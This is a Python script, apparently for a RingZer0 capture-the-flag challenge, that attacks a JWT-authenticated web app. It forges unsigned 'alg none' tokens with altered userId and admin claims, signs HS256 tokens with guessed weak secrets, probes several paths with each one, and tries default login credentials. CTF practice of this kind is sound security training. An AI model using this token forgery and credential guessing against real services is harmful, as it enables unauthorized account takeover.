#!/usr/bin/env python3
import base64
import hashlib
import hmac
import json
import re
from urllib.parse import urljoin

import requests


BASE = "http://challenges.ringzer0ctf.com:10350/"
PATHS = [
    "/",
    "/login",
    "/index.php",
    "/home",
    "/portal",
    "/dashboard",
    "/admin",
    "/flag",
    "/princess",
    "/bubba",
]


def b64url_decode(data):
    data += "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data.encode())


def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def decode_jwt(token):
    header, payload, sig = token.split(".")
    return json.loads(b64url_decode(header)), json.loads(b64url_decode(payload)), sig


def unsigned_token(payload, alg="none"):
    header = {"typ": "JWT", "alg": alg}
    return b64url_encode(json.dumps(header, separators=(",", ":")).encode()) + "." + b64url_encode(json.dumps(payload, separators=(",", ":")).encode()) + "."


def hs256_token(payload, secret):
    header = {"typ": "JWT", "alg": "HS256"}
    signing = b64url_encode(json.dumps(header, separators=(",", ":")).encode()) + "." + b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), signing.encode(), hashlib.sha256).digest()
    return signing + "." + b64url_encode(sig)


def summarize(resp):
    text = resp.text
    interesting = []
    for pat in [r"FLAG-[A-Za-z0-9_\-{}]+", r"flag[^<]{0,120}", r"error[^<]{0,120}", r"invalid[^<]{0,120}", r"welcome[^<]{0,120}", r"admin[^<]{0,120}"]:
        interesting.extend(re.findall(pat, text, flags=re.I))
    title = re.findall(r"<title[^>]*>(.*?)</title>", text, flags=re.I | re.S)
    return {
        "status": resp.status_code,
        "loc": resp.headers.get("Location"),
        "auth_resp": bool(resp.headers.get("Authorization")),
        "len": len(text),
        "title": title[:1],
        "hits": interesting[:5],
        "snippet": re.sub(r"\s+", " ", text[:220]),
    }


def request_path(session, path, token=None, method="GET", data=None):
    headers = {}
    if token:
        headers["Authorization"] = "Bearer " + token
    url = urljoin(BASE, path.lstrip("/"))
    return session.request(method, url, headers=headers, data=data, timeout=15, allow_redirects=False)


def main():
    s = requests.Session()
    s.headers.update({"User-Agent": "codex-ctf-jwt-probe/1.0"})
    first = s.get(BASE, timeout=15, allow_redirects=True)
    token = first.headers["Authorization"].split(None, 1)[1]
    header, payload, sig = decode_jwt(token)
    print("=== base jwt ===")
    print(json.dumps({"header": header, "payload": payload, "sig_len": len(sig)}, indent=2, sort_keys=True))

    candidates = [("original", token)]
    for uid in [1, 2, 3, 1000, "1", True]:
        mod = dict(payload)
        mod["userId"] = uid
        candidates.append((f"none_userId_{uid!r}", unsigned_token(mod)))
    for extra in [{"admin": True}, {"role": "admin"}, {"isAdmin": True}, {"username": "admin"}]:
        mod = dict(payload)
        mod.update(extra)
        candidates.append((f"none_extra_{extra}", unsigned_token(mod)))
    for secret in ["", "secret", "password", "public", "nsec", "ringzer0"]:
        mod = dict(payload)
        mod["userId"] = 1
        candidates.append((f"hs256_user1_secret_{secret!r}", hs256_token(mod, secret)))

    print("=== path/token matrix ===")
    for name, cand in candidates:
        print(f"--- token {name} ---")
        for path in PATHS:
            resp = request_path(s, path, cand)
            summary = summarize(resp)
            print(path, json.dumps(summary, sort_keys=True))

    print("=== login behavior ===")
    for creds in [
        {"username": "", "passwd": "", "signin": "signin"},
        {"username": "admin", "passwd": "admin", "signin": "signin"},
        {"username": "bubba", "passwd": "bubba", "signin": "signin"},
        {"username": "prince", "passwd": "bubba", "signin": "signin"},
    ]:
        resp = request_path(s, "/login", method="POST", data=creds)
        print(creds, json.dumps(summarize(resp), sort_keys=True), "auth=", resp.headers.get("Authorization", "")[:80])


if __name__ == "__main__":
    raise SystemExit(main())
